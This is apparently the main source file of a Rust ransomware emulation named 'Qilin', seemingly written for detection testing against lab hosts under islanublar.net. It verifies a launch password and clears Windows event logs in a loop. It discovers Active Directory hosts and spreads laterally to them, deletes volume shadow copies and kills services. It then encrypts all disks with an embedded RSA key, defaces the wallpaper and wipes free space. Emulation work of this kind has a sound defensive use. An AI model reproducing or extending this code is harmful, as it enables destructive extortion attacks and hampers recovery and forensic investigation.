cfg_select! {
    feature = "detections-only" => {
        mod discovery;
        mod propagation;
        use discovery::adsweep;
        use crate::propagation::{remote_prop, drop_malcolm};
        use crate::impact::set_registry_key_dword;
        use windows_registry::LOCAL_MACHINE;
    }
    _ => {}
}

use std::process::exit;
use std::thread;
use std::time::Duration;
use clap::Parser;
use rsa::traits::PublicKeyParts;

use logging::{log_debug, log_info, log_warn, log_error};
use impact::{disable_vss, deface, disk_wipe, enumerate_and_encrypt};
use config::parse_config;
use windows::{
    Win32::Foundation::CloseHandle, 
    Win32::System::Threading::ReleaseMutex,
};

pub use crate::config::Host;
use crate::proc::exec_program;
use evasion::{clear_logs, verify_password, mutex_check};
use sysinfo::Disks;
use encryptliterals::{setup_string_literal_encryption, esl};

mod config;
mod logging;
mod proc;
mod encrypt;
mod impact;
mod evasion;

const ENC_THREAD_POOL_SIZE: usize = 12;

/// Definitions for all command line arguments
#[derive(Parser, Debug)]
struct Args {
    #[arg(long="pw")] /// --pw
    password: Option<String>,

    #[cfg(feature = "detections-only")]
    #[arg(long="spread")] // --spread
    prop_state: Option<bool>,

    //#[cfg(debug_assertions)]
    #[arg(long="dir")] /// --dir
    specific_directory: Option<String>,

    #[cfg(debug_assertions)]
    #[arg(long="decrypt")] /// --decrypt
    decrypt_mode: Option<bool>,
}

setup_string_literal_encryption!();

fn main() {
    log_info(String::from(esl!("=== Starting execution of Qilin... ===")));

    // Parse command line arguments
    let args = Args::parse();

    #[cfg(not(debug_assertions))]
    let encrypt_mode = true;

    #[cfg(debug_assertions)]
    let encrypt_mode = match args.decrypt_mode.clone() {
        Some(d) => !d,
        None => {
            true
        }
    };

    let specific_dir = match args.specific_directory.clone() {
        Some(p) => p,
        None => String::from("")
    };

    // Verify password to continue execution (non-cleanup)
    if encrypt_mode {
        let password = match args.password.clone() {
            Some(p) => p,
            None => {
                log_error(String::from(esl!("Failed to get password argument.")));
                exit(1);
            }
        };
        
        if !verify_password(&password) {
            log_error(format!("{}{}",esl!("Incorrect password provided: {}"), password));
            exit(2);
        }
    }
    #[cfg(debug_assertions)]
    if !encrypt_mode {
        log_info(String::from(esl!("Running in decrypt mode.")));
    }

    // Perform mutex check
    let mutex_handle = match mutex_check() {
        Ok(h) => h,
        Err(e) => {
            log_error(format!("{}: {:?}", esl!("Unable to perform mutex check"), e));
            exit(3);
        }
    };

    // Get embedded RSA public key
    let public_key = match encrypt::get_rsa_public_key() {
        Ok(s) => s,
        Err(e) => {
            log_error(format!("{}", e));
            exit(5);
        }
    };
    log_debug(format!("{}{}", esl!("Loaded public key with size: "), public_key.size()));

    // Parse JSON config into data structure
    let config = match parse_config() {
        Ok(a) => a,
        Err(e) => {
            log_error(format!("{}{}", esl!("Failed to parse config: "), e));
            exit(6);
        },
    };
    let h = Host::new(config);
    log_info(format!("{}{}", esl!("Successfully parsed JSON config. Current configuration: "), h));

    // Set up threadpools
    let pool = match rayon::ThreadPoolBuilder::new().num_threads(ENC_THREAD_POOL_SIZE).build() {
        Ok(p) => p,
        Err(e) => {
            log_error(format!("{}: {}", esl!("Failed to create thread pool: "), e));
            exit(2);
        }
    };
    log_info(format!("{} {}", esl!("Created encryption thread pool of size"), pool.current_num_threads()));

    #[cfg(feature = "detections-only")]
    let mut handles = vec![];

    if encrypt_mode {
        thread::spawn(|| {
            loop {
                // uses Powershell command to wipe Windows Event Logs
                clear_logs(); 
                thread::sleep(Duration::from_secs(45));
            }
        });

        // Uses Powershell to perform discovery on the domain using the Active-Directory module
        #[cfg(feature = "detections-only")]
        let _spread_check = match args.prop_state.clone() {
            Some(s) => {
                if s == true {
                    let hostlist = adsweep();
                    let valid_target: Vec<String> = vec![format!("{}", esl!("mammoth.islanublar.net")), format!("{}", esl!("stego.islanublar.net")), format!("{}", esl!("dimetrodon.islanublar.net")), format!("{}", esl!("pterodactyl.islanublar.net")), format!("{}", esl!("megalo.islanublar.net")), format!("{}", esl!("cerato.islanublar.net"))];
                    if !hostlist.is_empty() {
                        set_registry_key_dword(&format!("{}", esl!("SYSTEM\\CurrentControlSet\\Services\\LanmanServer\\Parameters")), &format!("{}", esl!("MaxMpxCt")), 65535, LOCAL_MACHINE);
                        if drop_malcolm() == true {
                            for host in hostlist {
                                if valid_target.contains(&host) {
                                    log_info(format!("{}{}", esl!("Starting lateral movement on host "), host));
                                    let thread_handle = thread::spawn(move || {
                                        log_info(format!("{:?}{:?}", esl!("Starting lateral movement on: "), host));
                                        remote_prop(&host);
                                    });
                                    handles.push(thread_handle);
                                }
                            }
                        }
                    }        
                }
                else if s == false {
                    log_info(String::from(esl!("Propagation flag set to false. Running in single target mode.")));
                }
            }
            None => {
                log_info(String::from(esl!("Propagation flag not found. Running in single target mode.")));
            }
        };

        // Disable VSS by starting the service if not running, purging copies, then stopping
        disable_vss();
        h.kill_services_for_encryption();

        log_info(format!("{}", esl!("Attempting to enable symbolic links...")));
        match exec_program(&format!("{}", esl!("fsutil")), &format!("{}", esl!("behavior set SymlinkEvaluation R2R:1"))) {
            Ok(_) => {},
            Err(e) => {
                log_error(format!("{}{}", esl!("Failed to parse execute set remote-to-remote symbolic links: "), e));
            }     
        };
        match exec_program(&format!("{}", esl!("fsutil")), &format!("{}", esl!("behavior set SymlinkEvaluation R2L:1"))) {
            Ok(_) => {},
            Err(e) => {
                log_error(format!("{}{}", esl!("Failed to parse execute set remote-to-local symbolic links: "), e));
            }     
        };
    }

    let mut start_tasks: Vec<String> = Vec::new();
    
    if encrypt_mode {
        log_info(String::from(esl!("Discovering disks to encrypt.")));
    } else {
        log_info(String::from(esl!("Discovering disks to decrypt.")));
    }

    // Discover disks and drives
    let disk_map = Disks::new_with_refreshed_list();
    let drives: Vec<&sysinfo::Disk> = disk_map.list().to_owned().iter().collect();
    let disks = drives.clone();

    if specific_dir.len() == 0 {
        for disk in disks {
            match disk.mount_point().to_str() {
                Some(s) => {
                    log_info(format!("{}{:?}", esl!("Discovered disk mount point: "), disk.mount_point()));
                    start_tasks.push(s.to_string());
                },
                None => {
                    log_info(format!("{}{:?}", esl!("Failed to parse mount point string for disk: "), disk.mount_point()));
                }
            }
        }
    } else {
        log_info(format!("{} {}", esl!("Processing specific directory:"), specific_dir));
        start_tasks.push(specific_dir);
    }

    // Perform encryption/decryption tasks
    if start_tasks.len() == 0 {
        log_warn(String::from(esl!("No suitable tasks found to process.")));
    } else {
        if encrypt_mode {
            match enumerate_and_encrypt(&pool, &h, &start_tasks, &public_key) {
                Ok(processed_files) => {
                    log_info(format!("{} {} {}", esl!("Finished encryption. Total of"), processed_files.len(), esl!("files found and processed.")));
                }
                Err(e) => {
                    log_error(format!("{}: {}", esl!("Failed to encrypt files"), e));
                }
            }
        } else {
            #[cfg(debug_assertions)]
            match impact::enumerate_and_decrypt(&pool, &h, &start_tasks, &public_key) {
                Ok(processed_files) => {
                    log_info(format!("{} {} {}", esl!("Finished decryption. Total of"), processed_files.len(), esl!("files found and recovered.")));
                }
                Err(e) => {
                    log_error(format!("{}: {}", esl!("Failed to decrypt files"), e));
                }
            }
        }
    }

    if encrypt_mode {
        log_info(String::from(esl!("Performing wallpaper defacement")));
        deface();
        
        for drive in drives {
            log_info(format!("{}{:?}", esl!("Wiping deleted data from drive: "), drive.mount_point()));
            match drive.mount_point().to_str() {
                Some(s) => {
                    disk_wipe(s);
                },
                None => {
                    log_info(format!("{}{:?}", esl!("Failed to parse mount point string for drive to wipe: "), drive.mount_point()));
                }
            }
        }

        // wait for all open thread handles to resolve before exiting
        #[cfg(feature = "detections-only")]
        for handle in handles {
            handle.join().unwrap();
        }

        println!("{}", esl!(" _     _  __        __ _           _                                   \n| |   (_)/ _|      / _(_)         | |                                  \n| |    _| |_ ___  | |_ _ _ __   __| |___    __ _  __      ____ _ _   _ \n| |   | |  _/ _ \\ |  _| | '_ \\ / _` / __|  / _` | \\ \\ /\\ / / _` | | | |\n| |___| | ||  __/ | | | | | | | (_| \\__ \\ | (_| |  \\ V  V / (_| | |_| |\n\\_____/_|_| \\___| |_| |_|_| |_|\\__,_|___/  \\__,_|   \\_/\\_/ \\__,_|\\__, |\n                                                                  __/ |\n                                                                 |___/ "));
    }

    log_info(String::from(esl!("Finished. Goodbye.")));
    
    unsafe {
        let _ = ReleaseMutex(mutex_handle);
        let _ = CloseHandle(mutex_handle);
    }
}
